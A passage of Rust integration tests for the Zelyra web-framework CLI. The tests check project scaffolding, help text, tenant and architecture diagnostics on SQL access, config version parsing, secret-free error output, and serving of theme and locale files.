    let setup = Command::new(binary())
        .args(["db", "setup", root.join("main.zyl").to_str().unwrap()])
        .env(
            "DATABASE_URL",
            "mariadb://secret-user:top-secret@127.0.0.1:1/nonexistent",
        )
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .expect("database setup should return a safe diagnostic");
    assert!(!setup.status.success());
    let output = format!(
        "{}{}",
        String::from_utf8_lossy(&setup.stdout),
        String::from_utf8_lossy(&setup.stderr)
    );
    assert!(!output.contains("top-secret"), "{output}");
    assert!(!output.contains("secret-user"), "{output}");

    fs::remove_dir_all(root).unwrap();
}

#[test]
fn command_help_is_available_in_english() {
    let output = Command::new(binary())
        .args(["fmt", "--help"])
        .env("ZELYRA_LANGUAGE", "en")
        .output()
        .expect("zelyra binary should run");
    assert!(output.status.success());
    let help = String::from_utf8_lossy(&output.stdout);
    assert!(help.contains("Command: zelyra fmt <file.zyl> [--check]"));
    assert!(help.contains("do not write changes"));

    let database_apply = Command::new(binary())
        .args(["db", "apply", "--help"])
        .env("ZELYRA_LANGUAGE", "en")
        .output()
        .expect("database apply help command should run");
    assert!(database_apply.status.success());
    let database_apply_help = String::from_utf8_lossy(&database_apply.stdout);
    assert!(database_apply_help.contains("--phase expand|backfill|contract"));
    assert!(database_apply_help.contains("--confirm-contract"));

    let database = Command::new(binary())
        .args(["db", "--help"])
        .env("ZELYRA_LANGUAGE", "en")
        .output()
        .expect("database help command should run");
    assert!(database.status.success());
    let database_help = String::from_utf8_lossy(&database.stdout);
    assert!(database_help.contains("ZELYRA_DATABASE_<NAME>_URL"));
    assert!(database_help.contains("DATABASE_URL"));

    let package = Command::new(binary())
        .args(["package", "--help"])
        .env("ZELYRA_LANGUAGE", "en")
        .output()
        .expect("package help command should run");
    assert!(package.status.success());
    let package_help = String::from_utf8_lossy(&package.stdout);
    assert!(package_help.contains("cache clean [--apply]"));
    assert!(package_help.contains("update --plan <file.toml>"));
    assert!(package_help.contains("verify --dependencies"));
    assert!(package_help.contains("Build a static index"));
}

#[test]
fn invoice_tutorial_creates_a_checkable_project_without_overwriting() {
    let directory = temporary_directory("invoice-tutorial");
    let tutorial = run(&[
        "--tutorial",
        "invoice",
        directory.to_str().unwrap(),
        "--no-start",
    ]);
    assert!(
        tutorial.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&tutorial.stdout),
        String::from_utf8_lossy(&tutorial.stderr)
    );
    let source = fs::read_to_string(directory.join("main.zyl")).unwrap();
    assert!(source.contains("import \"src/customers.zyl\" as customers"));
    assert!(source.contains("import \"src/invoices.zyl\" as invoices"));
    let feature_sources = ["customers", "items", "invoices", "dashboard"]
        .map(|name| fs::read_to_string(directory.join(format!("src/{name}.zyl"))).unwrap())
        .join("\n");
    for section in [
        "table customers",
        "table items",
        "table invoices",
        "table invoice_lines",
        "tableview InvoiceDashboard",
    ] {
        assert!(
            feature_sources.contains(section),
            "tutorial source omitted {section}"
        );
    }
    assert!(directory.join("src/database.zyl").is_file());
    assert!(directory.join("src/shell.zyl").is_file());
    assert_eq!(
        fs::read_to_string(directory.join("zelyra.tutorial")).unwrap(),
        "invoice-v1\n"
    );
    let seed = fs::read_to_string(directory.join("invoice-tutorial.seed.sql")).unwrap();
    assert!(seed.contains("RE-2026-001"));
    assert!(seed.contains("WHERE NOT EXISTS"));
    let local_env = fs::read_to_string(directory.join(".env")).unwrap();
    assert!(local_env.contains("ZELYRA_DATABASE_MAIN_URL=mariadb://zelyra:"));
    assert!(local_env.contains("DATABASE_URL=mariadb://zelyra:"));
    assert!(!String::from_utf8_lossy(&tutorial.stdout).contains("MARIADB_PASSWORD="));
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let permissions = fs::metadata(directory.join(".env")).unwrap().permissions();
        assert_eq!(permissions.mode() & 0o777, 0o600);
    }
    assert!(feature_sources.contains("customers::Customer"));
    assert!(String::from_utf8_lossy(&tutorial.stdout).contains("zelyra setup --all"));
    assert!(
        String::from_utf8_lossy(&tutorial.stdout)
            .contains("application URL after startup: http://127.0.0.1:"),
        "tutorial output omitted the URL: {}",
        String::from_utf8_lossy(&tutorial.stdout)
    );
    let shell = fs::read_to_string(directory.join("src/shell.zyl")).unwrap();
    assert!(shell.contains("<html data-z-ui"));
    assert!(shell.contains("<AppShell"));

    let overwrite = run(&["--tutorial", "invoice", directory.to_str().unwrap()]);
    assert!(!overwrite.status.success());
    assert!(directory.join(".env").is_file());

    let check = run(&["check", directory.join("main.zyl").to_str().unwrap()]);
    assert!(
        check.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&check.stdout),
        String::from_utf8_lossy(&check.stderr)
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn mysql_schema_create_emits_checked_ddl_without_connecting_to_a_database() {
    let source = r#"
database main {
    engine: mysql
    database: "zelyra_ci"
}

table customers {
    id: Id primary auto
    email: String(100) required unique
}

fn main() {}
"#;
    let (directory, path) = temporary_project_source("mysql-schema-create", source);
    let check = run(&["check", path.to_str().unwrap()]);
    assert!(
        check.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&check.stdout),
        String::from_utf8_lossy(&check.stderr)
    );

    let schema = run(&["db", "create", path.to_str().unwrap()]);
    assert!(
        schema.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&schema.stdout),
        String::from_utf8_lossy(&schema.stderr)
    );
    assert!(String::from_utf8_lossy(&schema.stdout).contains("CREATE TABLE"));
    assert!(schema.stderr.is_empty());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn tenant_projects_reject_unscoped_tableviews_of_tenant_owned_tables() {
    let directory = temporary_directory("tenant-unscoped-tableview");
    fs::create_dir_all(&directory).unwrap();
    let mut source = fs::read_to_string(example("tenant_crud.zyl")).unwrap();
    source.push_str(
        r#"

struct InvoiceSummary {
    id: Id
    title: String
}

tableview InvoiceSummaryView {
    source sql<InvoiceSummary[]> {
        SELECT id, title FROM invoices
    }
    columns { id title }
}
"#,
    );
    let path = directory.join("main.zyl");
    fs::write(&path, &source).unwrap();

    let check = run(&["check", path.to_str().unwrap()]);
    assert!(!check.status.success());
    assert!(
        String::from_utf8_lossy(&check.stderr).contains("E-TENANT-003"),
        "stderr: {}",
        String::from_utf8_lossy(&check.stderr)
    );
    assert!(String::from_utf8_lossy(&check.stderr).contains("invoices"));

    let qualified = source.replace("FROM invoices", "FROM billing.invoices");
    fs::write(&path, qualified).unwrap();
    let check = run(&["check", path.to_str().unwrap()]);
    assert!(!check.status.success());
    assert!(String::from_utf8_lossy(&check.stderr).contains("E-TENANT-003"));

    let mut quoted = fs::read_to_string(example("tenant_crud.zyl")).unwrap();
    quoted.push_str(
        r#"

struct InvoiceSummary {
    id: Id
    title: String
}

fn load_invoices() uses Database {
    rows = sql<InvoiceSummary[]> { SELECT id, title FROM "invoices" }
}
"#,
    );
    fs::write(&path, quoted).unwrap();
    let check = run(&["check", path.to_str().unwrap()]);
    assert!(!check.status.success());
    assert!(
        String::from_utf8_lossy(&check.stderr).contains("E-TENANT-003"),
        "stderr: {}",
        String::from_utf8_lossy(&check.stderr)
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn language_compatibility_line_is_enforced_and_legacy_projects_stay_supported() {
    let directory = temporary_directory("language-compatibility-line");
    fs::create_dir_all(&directory).unwrap();
    fs::write(
        directory.join("main.zyl"),
        "fn main() { print(\"compatible\") }\n",
    )
    .unwrap();
    let config = directory.join("zelyra.toml");
    fs::write(
        &config,
        "[project]\nname = \"compatibility-fixture\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n",
    )
    .unwrap();
    let supported = run(&["check", directory.join("main.zyl").to_str().unwrap()]);
    assert!(
        supported.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&supported.stdout),
        String::from_utf8_lossy(&supported.stderr)
    );

    fs::write(
        &config,
        "[project]\nname = \"compatibility-fixture\"\nversion = \"0.1.0\"\nzelyra = \"0.1\" # supported line\n",
    )
    .unwrap();
    let commented = run(&["check", directory.join("main.zyl").to_str().unwrap()]);
    assert!(commented.status.success());

    fs::write(
        &config,
        "[project]\nname = \"compatibility-fixture\"\nversion = \"0.1.0\"\nzelyra = \"0.1#unsupported\"\n",
    )
    .unwrap();
    let hash_in_value = run(&["check", directory.join("main.zyl").to_str().unwrap()]);
    assert!(!hash_in_value.status.success());
    assert!(String::from_utf8_lossy(&hash_in_value.stderr).contains("E-LANG-001"));

    fs::write(
        &config,
        "[project]\nname = \"compatibility-fixture\"\nversion = \"0.1.0\"\nzelyra = \"0.2\"\n",
    )
    .unwrap();
    let unsupported = run(&["check", directory.join("main.zyl").to_str().unwrap()]);
    assert!(!unsupported.status.success());
    assert!(String::from_utf8_lossy(&unsupported.stderr).contains("E-LANG-001"));

    fs::write(
        &config,
        "[project]\nname = \"legacy-fixture\"\nversion = \"0.1.0\"\n",
    )
    .unwrap();
    let legacy = run(&["check", directory.join("main.zyl").to_str().unwrap()]);
    assert!(legacy.status.success());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn new_mariadb_project_propagates_the_selected_web_port() {
    let directory = temporary_directory("new-web-port");
    let web_host_port = free_test_port();
    let database_host_port = loop {
        let port = free_test_port();
        if port != web_host_port {
            break port;
        }
    };
    let output = run(&[
        "new",
        directory.to_str().unwrap(),
        "--mariadb",
        "--web-port",
        "8080",
        "--host-port",
        &web_host_port,
        "--db-host-port",
        &database_host_port,
    ]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_generated_database_module(&directory);
    let env_example = fs::read_to_string(directory.join(".env.example")).unwrap();
    let env_file = fs::read_to_string(directory.join(".env")).unwrap();
    let compose = fs::read_to_string(directory.join("docker-compose.mariadb.yml")).unwrap();
    assert!(env_example.contains("ZELYRA_WEB_PORT=8080"));
    assert!(env_example.contains("ZELYRA_LANGUAGE=de"));
    assert!(env_example.contains("ZELYRA_LEVEL=learn"));
    assert!(env_example.contains("ZELYRA_ALLOWED_HOSTS=localhost,127.0.0.1,[::1]"));
    assert!(compose.contains("0.0.0.0:${ZELYRA_WEB_PORT:-8080}"));
    assert!(compose.contains("ZELYRA_LANGUAGE: ${ZELYRA_LANGUAGE:-de}"));
    assert!(compose.contains("ZELYRA_LEVEL: ${ZELYRA_LEVEL:-learn}"));
    assert!(compose.contains("${ZELYRA_ALLOWED_HOSTS:-localhost,127.0.0.1,[::1]}"));
    assert!(env_example.contains(&format!("ZELYRA_HOST_PORT={web_host_port}")));
    assert!(env_example.contains(&format!("ZELYRA_DB_HOST_PORT={database_host_port}")));
    assert!(env_file.contains("ZELYRA_DATABASE_MAIN_URL=mariadb://zelyra:"));
    assert!(env_file.contains("ZELYRA_LANGUAGE=de"));
    assert!(env_file.contains("ZELYRA_LEVEL=learn"));
    assert!(String::from_utf8_lossy(&output.stdout)
        .contains(&format!("http://127.0.0.1:{web_host_port}")));
    assert!(env_file.contains("ZELYRA_ALLOWED_HOSTS=localhost,127.0.0.1,[::1]"));
    assert!(env_file.contains("# ZELYRA_WEB_PORT=8080"));
    assert!(env_file.contains(&format!("# ZELYRA_HOST_PORT={web_host_port}")));
    assert!(env_file.contains("# ZELYRA_FEATURE_API=true"));
    assert!(env_file.contains("# ZELYRA_MFA_ENCRYPTION_KEY="));
    assert!(env_file.contains("# ZELYRA_SMTP_PASSWORD="));
    assert!(env_file
        .contains("# zelyra schedule export main.zyl --format cron --output deploy/zelyra.cron"));
    assert!(env_file.contains(
        "# Review deploy/zelyra.cron, then add its appropriate lines with `crontab -e`."
    ));
    assert!(!env_file.contains("\nZELYRA_FEATURE_API=true"));
    assert!(!env_file.contains("\nZELYRA_MFA_ENCRYPTION_KEY="));
    assert!(env_file.contains(&format!("ZELYRA_DB_HOST_PORT={database_host_port}")));
    assert!(!env_file.contains("change-me"));
    assert!(compose.contains(&format!(
        "127.0.0.1:${{ZELYRA_HOST_PORT:-{web_host_port}}}:${{ZELYRA_WEB_PORT:-8080}}"
    )));
    assert!(compose.contains(&format!(
        "127.0.0.1:${{ZELYRA_DB_HOST_PORT:-{database_host_port}}}:3306"
    )));
    for setting in [
        "ZELYRA_FEATURE_API: ${ZELYRA_FEATURE_API:-true}",
        "ZELYRA_AUTH_TOKEN: ${ZELYRA_AUTH_TOKEN:-}",
        "ZELYRA_MFA_ENCRYPTION_KEY: ${ZELYRA_MFA_ENCRYPTION_KEY:-}",
    ] {
        assert!(
            compose.contains(setting),
            "missing Compose forwarding: {setting}"
        );
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn new_standard_layout_generates_a_checkable_project_tree() {
    let directory = temporary_directory("new-standard-layout");
    let created = Command::new(binary())
        .args(["new", directory.to_str().unwrap(), "--layout", "standard"])
        .output()
        .unwrap();
    assert!(
        created.status.success(),
        "{}",
        String::from_utf8_lossy(&created.stderr)
    );
    let expected_files = [
        "schema/tables.zyl",
        "domain/dashboard/actions.zyl",
        "routes/web.zyl",
        "assets/.keep",
        "public/.keep",
    ];
    for file in expected_files {
        assert!(directory.join(file).is_file(), "missing {file}");
    }
    let manifest = fs::read_to_string(directory.join("zelyra.toml")).unwrap();
    assert!(manifest.contains("layout = \"standard\""));

    let entry = directory.join("main.zyl");
    let generated_main = fs::read_to_string(&entry).unwrap();
    assert!(generated_main.contains("import \"domain::dashboard::actions\" as dashboard"));
    let checked = Command::new(binary())
        .args(["check", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        checked.status.success(),
        "{}",
        String::from_utf8_lossy(&checked.stderr)
    );
    let executed = Command::new(binary())
        .args(["run", entry.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        executed.status.success(),
        "{}",
        String::from_utf8_lossy(&executed.stderr)
    );
    assert!(String::from_utf8_lossy(&executed.stdout).contains("Welcome to your Zelyra project"));
    let migration = Command::new(binary())
        .args([
            "migrate-layout",
            "--check",
            entry.to_str().unwrap(),
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert!(
        migration.status.success(),
        "{}",
        String::from_utf8_lossy(&migration.stderr)
    );
    let migration_report: serde_json::Value = serde_json::from_slice(&migration.stdout).unwrap();
    assert_eq!(migration_report["schema_version"], 2);
    assert_eq!(migration_report["mode"], "read-only-check");
    assert_eq!(migration_report["summary"]["manual_review"], 0);
    let existing_domain = migration_report["files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|file| file["path"] == "domain/dashboard/actions.zyl")
        .unwrap();
    assert_eq!(existing_domain["rule"], "LAYOUT-PLACEMENT-001");
    assert_eq!(existing_domain["span"]["line"], 1);
    assert_eq!(existing_domain["declarations"][0]["kind"], "function");
    assert_eq!(
        existing_domain["declarations"][0]["name"],
        "welcome_message"
    );
    assert_eq!(existing_domain["declarations"][0]["span"]["line"], 1);
    fs::remove_dir_all(directory.join("assets")).unwrap();
    let invalid = Command::new(binary())
        .args(["check", entry.to_str().unwrap(), "--format=json"])
        .output()
        .unwrap();
    assert!(!invalid.status.success());
    let diagnostics: serde_json::Value = serde_json::from_slice(&invalid.stdout).unwrap();
    assert_eq!(diagnostics["diagnostics"][0]["code"], "E-LAYOUT-002");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn strict_architecture_rejects_route_declarations_inside_domain_modules() {
    let directory = temporary_directory("strict-architecture");
    for path in ["schema", "domain", "routes", "public", "assets"] {
        fs::create_dir_all(directory.join(path)).unwrap();
    }
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"strict-test\"\nlayout = \"standard\"\nstrict_architecture = true\n",
    )
    .unwrap();
    fs::write(
        directory.join("main.zyl"),
        "import \"domain::bad\" as bad\nfn main() {}\n",
    )
    .unwrap();
    fs::write(
        directory.join("domain/bad.zyl"),
        "page \"/misplaced\" { html { <p>misplaced</p> } }\n",
    )
    .unwrap();
    let checked = Command::new(binary())
        .args([
            "check",
            directory.join("main.zyl").to_str().unwrap(),
            "--format=json",
        ])
        .output()
        .unwrap();
    assert!(!checked.status.success());
    let report: serde_json::Value = serde_json::from_slice(&checked.stdout).unwrap();
    assert_eq!(report["diagnostics"][0]["code"], "E-ARCH-001");
    assert_eq!(report["diagnostics"][0]["file"], "domain/bad.zyl");
    assert_eq!(report["diagnostics"][0]["span"]["start"]["line"], 1);
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn strict_architecture_checks_reachable_route_sql_and_preserves_domain_writes() {
    fn check_project(name: &str, route: &str, domain: Option<&str>) -> serde_json::Value {
        let directory = temporary_directory(name);
        for path in ["schema", "domain", "routes", "public", "assets"] {
            fs::create_dir_all(directory.join(path)).unwrap();
        }
        fs::write(
            directory.join("zelyra.toml"),
            "[project]\nname = \"strict-route-sql\"\nlayout = \"standard\"\nstrict_architecture = true\n\n[capabilities]\ndatabase = true\n",
        )
        .unwrap();
        fs::write(
            directory.join("main.zyl"),
            "import \"schema::db\" as db\nimport \"routes::customers\" as routes\nfn main() {}\n",
        )
        .unwrap();
        fs::write(
            directory.join("schema/db.zyl"),
            "database Main { engine: mariadb }\ntable customers { id: Id primary auto name: String required access { read: [\"routes/customers.zyl\"] write: [\"domain/actions.zyl\"] } }\n",
        )
        .unwrap();
        fs::write(
            directory.join("routes/customers.zyl"),
            format!("import \"schema::db\" as db\n{route}"),
        )
        .unwrap();
        if let Some(domain) = domain {
            fs::write(
                directory.join("domain/actions.zyl"),
                format!("import \"schema::db\" as db\n{domain}"),
            )
            .unwrap();
        }
        let output = Command::new(binary())
            .args([
                "check",
                directory.join("main.zyl").to_str().unwrap(),
                "--format=json",
            ])
            .output()
            .unwrap();
        let report: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
        fs::remove_dir_all(directory).unwrap();
        report
    }

    let direct = check_project(
        "strict-route-sql-direct",
        "fn create_customer() -> Int uses Database {\n    sql { INSERT INTO customers (name) VALUES ('Ada') }\n    return 1\n}\napi POST \"/customers\" { handler create_customer output Int }\n",
        None,
    );
    let diagnostic = &direct["diagnostics"][0];
    assert_eq!(diagnostic["code"], "E-ARCH-002");
    assert_eq!(diagnostic["file"], "routes/customers.zyl");
    assert_eq!(diagnostic["span"]["start"]["line"], 3);

    let through_local_helper = check_project(
        "strict-route-sql-helper",
        "fn write_customer() -> Int uses Database {\n    sql { INSERT INTO customers (name) VALUES ('Ada') }\n    return 1\n}\nfn create_customer() -> Int { return write_customer() }\napi POST \"/customers\" { handler create_customer output Int }\n",
        None,
    );
    assert_eq!(through_local_helper["diagnostics"][0]["code"], "E-ARCH-002");

    let through_function_value = check_project(
        "strict-route-sql-function-value",
        "fn write_customer() -> Int uses Database {\n    sql { INSERT INTO customers (name) VALUES ('Ada') }\n    return 1\n}\nfn create_customer() -> Int uses Database {\n    saved = &write_customer\n    return saved()\n}\napi POST \"/customers\" { handler create_customer output Int }\n",
        None,
    );
    assert!(
        through_function_value["diagnostics"]
            .as_array()
            .unwrap()
            .iter()
            .any(|diagnostic| diagnostic["code"] == "E-ARCH-002"),
        "stored named function value bypassed strict architecture check: {through_function_value}"
    );

    let through_callback_parameter = check_project(
        "strict-route-sql-function-parameter",
        "fn write_customer(value: Int) -> Int uses Database {\n    sql { INSERT INTO customers (name) VALUES ('Ada') }\n    return value\n}\nfn invoke(callback: Function<(Int) -> Int> uses {Database}) -> Int uses Database { return callback(1) }\nfn create_customer() -> Int uses Database {\n    saved = &write_customer\n    return invoke(saved)\n}\napi POST \"/customers\" { handler create_customer output Int }\n",
        None,
    );
    assert!(
        through_callback_parameter["diagnostics"]
            .as_array()
            .unwrap()
            .iter()
            .any(|diagnostic| diagnostic["code"] == "E-ARCH-002"),
        "statically named callback argument was not followed: {through_callback_parameter}"
    );

    let unresolved_callback = check_project(
        "strict-route-sql-unresolved-function-parameter",
        "fn invoke(callback: Function<(Int) -> Int> uses {Database}) -> Int uses Database { return callback(1) }\nfn create_customer(callback: Function<(Int) -> Int> uses {Database}) -> Int uses Database { return invoke(callback) }\napi POST \"/customers\" { handler create_customer output Int }\n",
        None,
    );
    let unresolved_callback_issue = unresolved_callback["diagnostics"]
        .as_array()
        .unwrap()
        .iter()
        .find(|diagnostic| diagnostic["code"] == "E-ARCH-005")
        .unwrap_or_else(|| {
            panic!("unresolved function callback was not rejected: {unresolved_callback}")
        });
    assert_eq!(unresolved_callback_issue["file"], "routes/customers.zyl");
    assert_eq!(unresolved_callback_issue["span"]["start"]["line"], 2);

    let through_returned_callback = check_project(
        "strict-route-sql-returned-function-value",
        "fn write_customer() -> Int uses Database {\n    sql { INSERT INTO customers (name) VALUES ('Ada') }\n    return 1\n}\nfn get_writer() -> Function<() -> Int> uses {Database} { return &write_customer }\nfn create_customer() -> Int uses Database {\n    saved = get_writer()\n    return saved()\n}\napi POST \"/customers\" { handler create_customer output Int }\n",
        None,
    );
    assert!(
        through_returned_callback["diagnostics"]
            .as_array()
            .unwrap()
            .iter()
            .any(|diagnostic| diagnostic["code"] == "E-ARCH-002"),
        "statically returned named callback was not followed: {through_returned_callback}"
    );

    let unresolved_returned_callback = check_project(
        "strict-route-sql-unresolved-returned-function-value",
        "fn echo_writer(callback: Function<() -> Int> uses {Database}) -> Function<() -> Int> uses {Database} { return callback }\nfn create_customer() -> Int uses Database {\n    saved = echo_writer(&write_customer)\n    return saved()\n}\nfn write_customer() -> Int uses Database { sql { INSERT INTO customers (name) VALUES ('Ada') } return 1 }\napi POST \"/customers\" { handler create_customer output Int }\n",
        None,
    );
    assert!(
        unresolved_returned_callback["diagnostics"]
            .as_array()
            .unwrap()
            .iter()
            .any(|diagnostic| diagnostic["code"] == "E-ARCH-005"),
        "unresolved returned Database callback was not rejected: {unresolved_returned_callback}"
    );

    let unresolved_pure_callback = check_project(
        "strict-route-sql-unresolved-pure-function-parameter",
        "fn invoke(callback: Function<(Int) -> Int>) -> Int { return callback(1) }\nfn route_handler(callback: Function<(Int) -> Int>) -> Int { return invoke(callback) }\napi GET \"/customers/value\" { handler route_handler output Int }\n",
        None,
    );
    assert!(
        unresolved_pure_callback["diagnostics"]
            .as_array()
            .unwrap()
            .iter()
            .all(|diagnostic| diagnostic["code"] != "E-ARCH-005"),
        "a callback without Database capability should not raise E-ARCH-005: {unresolved_pure_callback}"
    );

    let through_domain = check_project(
        "strict-route-sql-domain",
        "import \"domain::actions\" as actions\nfn create_customer() -> Int uses Database { return actions::create_customer() }\napi POST \"/customers\" { handler create_customer output Int }\n",
        Some("pub fn create_customer() -> Int uses Database {\n    sql { INSERT INTO customers (name) VALUES ('Ada') }\n    return 1\n}\n"),
    );
    assert!(
        through_domain["diagnostics"].as_array().unwrap().is_empty(),
        "unexpected diagnostics: {through_domain}"
    );

    let read_query = check_project(
        "strict-route-sql-read",
        "fn get_count() -> Int uses Database(read) { return sql<Int> { SELECT 1 FROM customers LIMIT 1 } }\napi GET \"/customers/count\" { handler get_count output Int }\n",
        None,
    );
    assert!(
        read_query["diagnostics"].as_array().unwrap().is_empty(),
        "unexpected diagnostics: {read_query}"
    );

    let unknown_query = check_project(
        "strict-route-sql-unknown",
        "fn get_value() -> Int uses Database { return sql<Int> { SELECT SLEEP(1) FROM customers } }\napi GET \"/customers/value\" { handler get_value output Int }\n",
        None,
    );
    assert_eq!(unknown_query["diagnostics"][0]["code"], "E-ARCH-003");

    let form_action = check_project(
        "strict-route-sql-form-action",
        "form CustomerCreate -> customers { fields { name } action save { sql { INSERT INTO customers (name) VALUES ('Ada') } } }\n",
        None,
    );
    assert_eq!(form_action["diagnostics"][0]["code"], "E-ARCH-002");

    let crud_action = check_project(
        "strict-route-sql-crud-action",
        "crud Customer -> customers { action archive { sql { UPDATE customers SET name = 'Archived' } } }\n",
        None,
    );
    assert_eq!(crud_action["diagnostics"][0]["code"], "E-ARCH-002");

    let stored_function_value_actions = check_project(
        "strict-route-sql-stored-function-value-actions",
        "fn write_customer() -> Int uses Database {\n    sql { UPDATE customers SET name = 'Ada' }\n    return 1\n}\nfn archive_customer() -> Int uses Database {\n    sql { UPDATE customers SET name = 'Archived' }\n    return 1\n}\nform CustomerCreate -> customers { action save { saved = &write_customer saved() } }\ncrud Customer -> customers { action archive { saved = &archive_customer saved() } }\n",
        None,
    );
    assert_eq!(
        stored_function_value_actions["diagnostics"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|diagnostic| diagnostic["code"] == "E-ARCH-002")
            .count(),
        2,
        "stored function value should be checked in both form and CRUD actions: {stored_function_value_actions}"
    );
}

#[test]
fn strict_architecture_keeps_domain_modules_independent_from_routes() {
    let directory = temporary_directory("strict-domain-route-import");
    for path in ["schema", "domain", "routes", "public", "assets"] {
        fs::create_dir_all(directory.join(path)).unwrap();
    }
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"strict-domain-route-import\"\nlayout = \"standard\"\nstrict_architecture = true\n",
    )
    .unwrap();
    fs::write(
        directory.join("main.zyl"),
        "import \"routes::web\" as web\nimport \"domain::actions\" as actions\nfn main() {}\n",
    )
    .unwrap();
    fs::write(
        directory.join("routes/web.zyl"),
        "pub fn route_data() -> Int { return 1 }\napi GET \"/value\" { handler route_data output Int }\n",
    )
    .unwrap();
    fs::write(
        directory.join("domain/actions.zyl"),
        "import \"routes::web\" as web\npub fn calculate() -> Int { return web::route_data() }\n",
    )
    .unwrap();
    let checked = Command::new(binary())
        .args([
            "check",
            directory.join("main.zyl").to_str().unwrap(),
            "--format=json",
        ])
        .output()
        .unwrap();
    let report: serde_json::Value = serde_json::from_slice(&checked.stdout).unwrap();
    assert_eq!(report["diagnostics"][0]["code"], "E-ARCH-004");
    assert_eq!(report["diagnostics"][0]["file"], "domain/actions.zyl");
    assert_eq!(report["diagnostics"][0]["span"]["start"]["line"], 1);
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn serve_loads_project_theme_and_locale_catalogs() {
    let directory = temporary_directory("serve-theme");
    fs::create_dir_all(&directory).unwrap();
    let source = directory.join("main.zyl");
    fs::write(
        &source,
        r#"page "/" {
    html {
        <html><head></head><body><div class="zelyra-app"><main><h1 data-zelyra-i18n="app.home_title"></h1><p data-zelyra-i18n="project.greeting"></p></main></div></body></html>
    }
}

"#,
    )
    .unwrap();
    let theme = ":root { --zelyra-color-accent: #e04b67; }\n";
    fs::write(directory.join("zelyra.theme.css"), theme).unwrap();
    fs::create_dir(directory.join("locales")).unwrap();
    fs::write(
        directory.join("locales/en.json"),
        r#"{"app.home_title":"Custom project title","project.greeting":"Welcome to our workshop"}"#,
    )
    .unwrap();

    let port = free_test_port();
    let address = format!("127.0.0.1:{port}");
    let mut server = Command::new(binary())
        .args(["serve", source.to_str().unwrap(), &address])
        .env("ZELYRA_LANGUAGE", "en")
        .env("ZELYRA_LEVEL", "work")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .expect("Zelyra server should start");

    let send_request = |path: &str| -> Result<String, String> {
        let socket_address: SocketAddr = address
            .parse()
            .map_err(|error| format!("invalid test server address: {error}"))?;
        for _ in 0..50 {
            if let Ok(mut stream) =
                TcpStream::connect_timeout(&socket_address, Duration::from_millis(100))
            {
                stream
                    .set_read_timeout(Some(Duration::from_secs(2)))
                    .map_err(|error| error.to_string())?;
                stream
                    .write_all(format!("GET {path} HTTP/1.1\r\nHost: localhost\r\n\r\n").as_bytes())
                    .map_err(|error| error.to_string())?;
                let mut response = String::new();
                stream
                    .read_to_string(&mut response)
                    .map_err(|error| error.to_string())?;
                if !response.is_empty() {
                    return Ok(response);
                }
            }
            std::thread::sleep(Duration::from_millis(40));
        }
        Err("Zelyra server did not answer before the test timeout".into())
    };

    let result = (|| {
        let page = send_request("/")?;
        let stylesheet = send_request("/__zelyra/theme.css")?;
        Ok::<_, String>((page, stylesheet))
    })();
    let _ = server.kill();
    let _ = server.wait();
    fs::remove_dir_all(&directory).unwrap();

    let (page, stylesheet) = result.unwrap_or_else(|error| panic!("{error}"));
    assert!(page.starts_with("HTTP/1.1 200 OK"));
    assert!(page.contains("Custom project title"));
    assert!(page.contains("Welcome to our workshop"));
    let built_in = page.find("data-z-ui-stylesheet").unwrap();
    let project = page.find("data-zelyra-theme=\"project\"").unwrap();
    assert!(built_in < project);
    assert!(stylesheet.starts_with("HTTP/1.1 200 OK"));
    assert!(stylesheet.contains("Content-Type: text/css; charset=utf-8\r\n"));
    assert!(stylesheet.contains("X-Content-Type-Options: nosniff\r\n"));
    assert!(stylesheet.contains("Cache-Control: no-cache\r\n"));
    assert!(stylesheet.ends_with(theme));
}
#[test]
fn serve_mounts_authenticated_package_settings_page_with_the_real_store() {
    let directory = temporary_directory("serve-module-settings");
    let packages = directory.join("packages/settings_demo");
    fs::create_dir_all(packages.join("src")).unwrap();
    fs::write(
        directory.join("zelyra.toml"),
        "[package]\nname = \"settings_app\"\nversion = \"1.0.0\"\nentry = \"main.zyl\"\n\n[capabilities]\ndatabase = true\n\n[dependencies.settings_demo]\npath = \"packages/settings_demo\"\nversion = \"^1.0\"\n",
    )
    .unwrap();
    fs::write(
        packages.join("zelyra.toml"),
        "[package]\nname = \"settings_demo\"\nversion = \"1.0.0\"\nentry = \"src/lib.zyl\"\n\n[settings.currency]\ntype = \"String\"\nrequired = false\ndefault = \"EUR\"\n",
    )
    .unwrap();
    fs::write(
        packages.join("src/lib.zyl"),
        "pub fn currency() -> String { module_setting<String>(\"currency\") }\n",
    )
    .unwrap();
    let auth_source = fs::read_to_string(
        Path::new(env!("CARGO_MANIFEST_DIR")).join("../examples/auth_crud_api.zyl"),
    )
    .unwrap();
    let source = directory.join("main.zyl");
    fs::write(
        &source,
        format!("import \"pkg:settings_demo\" as settings\n{auth_source}"),
    )
    .unwrap();
    let lock = Command::new(binary())
